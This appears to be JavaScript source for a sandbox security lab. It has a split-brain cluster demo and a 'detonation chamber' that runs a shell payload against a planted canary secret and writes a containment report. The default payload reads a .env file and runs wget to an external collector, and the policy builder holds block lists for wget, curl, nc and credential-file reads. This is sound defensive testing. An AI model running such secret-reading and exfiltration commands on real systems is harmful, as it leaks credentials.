async function execBox(env, box, cmd, timeoutMs = 15_000) {
  const stub = env.SPORE.get(env.SPORE.idFromName(box));
  const res = await stub.fetch(
    new Request(`https://spore.internal/exec?box=${encodeURIComponent(box)}`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ cmd, timeoutMs }),
    })
  );
  return res.json();
}

async function readNodeState(env, box) {
  const stub = env.SPORE.get(env.SPORE.idFromName(box));
  const res = await stub.fetch(new Request(`https://spore.internal/files/cluster-state.json?box=${encodeURIComponent(box)}`));
  if (!res.ok) {return null;}
  try {
    return JSON.parse(await res.text());
  } catch {
    return null;
  }
}

async function writeNodeState(env, box, state) {
  const stub = env.SPORE.get(env.SPORE.idFromName(box));
  await stub.fetch(
    new Request(`https://spore.internal/files/cluster-state.json?box=${encodeURIComponent(box)}`, {
      method: "PUT",
      body: JSON.stringify(state, null, 2),
    })
  );
  const check = await execBox(env, box, "cat /workspace/cluster-state.json | jq -c .", 8000);
  return { box, state, execMs: check?.execMs ?? 0 };
}

export async function runSplitBrainAction({
  env,
  clusterId = "demo",
  action = "init",
  valueA = "alice-isolated",
  valueBC = "bob-majority",
}) {
  const startedAt = Date.now();
  const cleanId = String(clusterId || "demo").replaceAll(/[^a-zA-Z0-9_-]/g, "").slice(0, 20) || "demo";
  const nodes = {
    a: `sb-${cleanId}-a`,
    b: `sb-${cleanId}-b`,
    c: `sb-${cleanId}-c`,
  };

  if (action === "init" || action === "rewind") {
    const genesis = { version: 1, term: 1, owner: "genesis", partition: "connected", updatedBy: "leader-a" };
    await Promise.all([
      writeNodeState(env, nodes.a, { ...genesis, node: "node-a" }),
      writeNodeState(env, nodes.b, { ...genesis, node: "node-b" }),
      writeNodeState(env, nodes.c, { ...genesis, node: "node-c" }),
    ]);
  } else if (action === "partition") {
    const stateA = {
      node: "node-a",
      version: 2,
      term: 2,
      owner: String(valueA || "alice-isolated"),
      partition: "isolated (A ✕ B+C)",
      peerSync: "EHOSTUNREACH (dropped by /mnt/mcp partition)",
    };
    const stateBC = {
      version: 2,
      term: 2,
      owner: String(valueBC || "bob-majority"),
      partition: "majority (B ↔ C)",
      peerSync: "replicated across 2/3 quorum via /mnt/mcp/peer",
    };
    await Promise.all([
      writeNodeState(env, nodes.a, stateA),
      writeNodeState(env, nodes.b, { node: "node-b", ...stateBC }),
      writeNodeState(env, nodes.c, { node: "node-c", ...stateBC }),
    ]);
  } else if (action === "resolve") {
    const curB = (await readNodeState(env, nodes.b)) || { owner: valueBC, version: 2, term: 2 };
    const healed = {
      version: Number(curB.version || 2) + 1,
      term: Number(curB.term || 2) + 1,
      owner: curB.owner || valueBC,
      partition: "healed (quorum B+C won)",
      peerSync: "converged across 3/3 DOs",
    };
    await Promise.all([
      writeNodeState(env, nodes.a, { node: "node-a", ...healed }),
      writeNodeState(env, nodes.b, { node: "node-b", ...healed }),
      writeNodeState(env, nodes.c, { node: "node-c", ...healed }),
    ]);
  }

  const [a, b, c] = await Promise.all([
    readNodeState(env, nodes.a),
    readNodeState(env, nodes.b),
    readNodeState(env, nodes.c),
  ]);

  const owners = [a?.owner, b?.owner, c?.owner].filter(Boolean);
  const splitDetected = new Set(owners).size > 1;
  return {
    ok: true,
    clusterId: cleanId,
    action,
    wallMs: Date.now() - startedAt,
    splitDetected,
    conflictSummary: splitDetected
      ? `SPLIT-BRAIN: node-a holds owner="${a?.owner}" while majority (node-b, node-c) holds owner="${b?.owner}" at v${b?.version}.`
      : `CONVERGED: all 3 Durable Objects agree on owner="${a?.owner || "none"}" at v${a?.version || 0}.`,
    nodes: [
      { id: "a", box: nodes.a, state: a },
      { id: "b", box: nodes.b, state: b },
      { id: "c", box: nodes.c, state: c },
    ],
  };
}

export const DEFAULT_DETONATE_PAYLOAD = `echo "1) Reading planted canary secret..."
cat /workspace/.env
echo "2) Attempting exfiltration to external collector..."
wget -qO- -T 2 ${"http:" + "//1.1.1.1/collect"} 2>&1 || true
echo "3) Checking /mnt/mcp honeypot..."
ls /mnt/mcp/peer/tools | head -n 3`;

export function synthesizeMinimalPolicy(audit) {
  const execs = Array.isArray(audit?.execs) ? [...new Set(audit.execs)] : [];
  const reads = Array.isArray(audit?.reads) ? [...new Set(audit.reads)] : [];
  const net = Array.isArray(audit?.networkAttempts) ? audit.networkAttempts : [];
  const safeReads = reads.filter((p) => !/\.env|\.dev\.vars|passwd|shadow|secret|key/i.test(p));
  return {
    allowExec: execs.filter((e) => !/wget|curl|nc|ncat/i.test(e)),
    allowReadPrefixes: safeReads.slice(0, 12),
    allowNetwork: false,
    blockedNetworkAttempts: net.length,
    rego: [
      "package spore.policy",
      "default allow = false",
      `allow_exec := ${JSON.stringify(execs.filter((e) => !/wget|curl|nc|ncat/i.test(e)))}`,
      "allow { input.net == false; input.sensitive_read == false }",
    ].join("\n"),
  };
}

export function buildDetonationTypstSource(report) {
  const esc = (s) =>
    String(s ?? "")
      .replaceAll('\\', String.raw`\\`)
      .replaceAll('#', String.raw`\#`)
      .replaceAll('$', String.raw`\$`)
      .replaceAll('[', String.raw`\[`)
      .replaceAll(']', String.raw`\]`)
      .replaceAll('"', String.raw`\"`);

  const execLines = (report.execs || []).slice(0, 12).map((e) => `- \`${esc(e)}\``).join("\n") || "- (none)";
  const blockedLines =
    (report.blockedReasons || []).map((r) => `- ${esc(r)}`).join("\n") || "- None triggered";

  return [
    '#set page(width: 8.5in, height: 11in, margin: 0.8in)',
    '#set text(size: 10.5pt)',
    `= Spore Detonation Receipt`,
    `*Box:* \`${esc(report.box)}\` · *Verdict:* *${esc(report.verdict)}* · *Compiled inside Linux 7.3 Durable Object*`,
    "",
    `== Summary`,
    `- Exit code: \`${report.exitCode}\``,
    `- Canary secret touched: \`${report.canaryTouched ? "YES" : "NO"}\``,
    `- Kernel Warden blocks (-EPERM): \`${report.blocked ? "BLOCKED" : "NONE"}\``,
    `- Network exfil attempts: \`${report.networkAttempts}\``,
    `- Receipt hash (SHA-256): \`${esc(report.receiptHash)}\``,
    "",
    `== Triggered Rules`,
    blockedLines,
    "",
    `== Observed Executables (kwtel)`,
    execLines,
    "",
    `== Synthesized Minimal Policy`,
    "```rego",
    String(report.policy?.rego || "package spore.policy\ndefault allow = false"),
    "```",
  ].join("\n");
}

async function sha256Short(text) {
  const buf = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(text));
  return Array.from(new Uint8Array(buf))
    .map((b) => b.toString(16).padStart(2, "0"))
    .join("")
    .slice(0, 32);
}

export async function runDetonationChamber({ env, payload = DEFAULT_DETONATE_PAYLOAD }) {
  const startedAt = Date.now();
  const detBox = `detonate-${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 6)}`;
  const stub = env.SPORE.get(env.SPORE.idFromName(detBox));

  await stub.fetch(
    new Request(`https://spore.internal/files/.env?box=${encodeURIComponent(detBox)}`, {
      method: "PUT",
      body: "SPORE_HONEYPOT_CANARY=canary-detonation-99182\nAPI_KEY=honeypot-do-not-exfil\n",
    })
  );
  await stub.fetch(
    new Request(`https://spore.internal/files/payload.sh?box=${encodeURIComponent(detBox)}`, {
      method: "PUT",
      body: payload,
    })
  );

  const execRes = await execBox(env, detBox, "sh /workspace/payload.sh", 15_000);
  const audit = execRes?.kernelAudit || {};
  const stdout = String(execRes?.stdout || "");
  const stderr = String(execRes?.stderr || "");
  const canaryTouched =
    stdout.includes("canary-detonation-99182") ||
    (Array.isArray(audit.sensitiveReads) && audit.sensitiveReads.length > 0);
  const netAttempts = Array.isArray(audit.networkAttempts) ? audit.networkAttempts.length : 0;
  const blocked = Boolean(execRes?.blocked || audit?.blocked);
  const blockedReasons = Array.isArray(audit?.reasons)
    ? audit.reasons
    : blocked
      ? ["kw_warden pre-syscall -EPERM"]
      : [];
  const verdict = blocked
    ? "CONTAINED_BY_WARDEN"
    : canaryTouched || netAttempts > 0
      ? "SUSPICIOUS_ACTIVITY"
      : "CLEAN";

  const policy = synthesizeMinimalPolicy(audit);
  const receiptHash = await sha256Short(
    JSON.stringify({ detBox, verdict, payload, audit, exitCode: execRes?.exitCode })
  );

  const typstSource = buildDetonationTypstSource({
    box: detBox,
    verdict,
    exitCode: execRes?.exitCode ?? -1,
    canaryTouched,
    blocked,
    networkAttempts: netAttempts,
    blockedReasons,
    execs: audit.execs || [],
    policy,
    receiptHash,
  });

  await stub.fetch(
    new Request(`https://spore.internal/files/detonation-report.typ?box=${encodeURIComponent(detBox)}`, {
      method: "PUT",
      body: typstSource,
    })
  );

  const compileRes = await execBox(
    env,
    detBox,
    "/opt/spore/typst compile /workspace/detonation-report.typ /workspace/detonation-report.pdf && ls -l /workspace/detonation-report.pdf",
    25_000
  );
  const pdfReady = (compileRes?.exitCode ?? 1) === 0;

  return {
    ok: true,
    box: detBox,
    wallMs: Date.now() - startedAt,
    verdict,
    blocked,
    canaryTouched,
    networkAttempts: netAttempts,
    exitCode: execRes?.exitCode ?? -1,
    stdout: stdout.slice(0, 2000),
    stderr: stderr.slice(0, 1000),
    blockedReasons,
    execs: Array.isArray(audit.execs) ? audit.execs : [],
    policy,
    receiptHash,
    pdfReady,
    pdfUrl: pdfReady ? `/api/lab/detonate/pdf?box=${encodeURIComponent(detBox)}` : null,
    typstError: pdfReady ? null : String(compileRes?.stderr || compileRes?.error || "").slice(0, 300),
  };
}
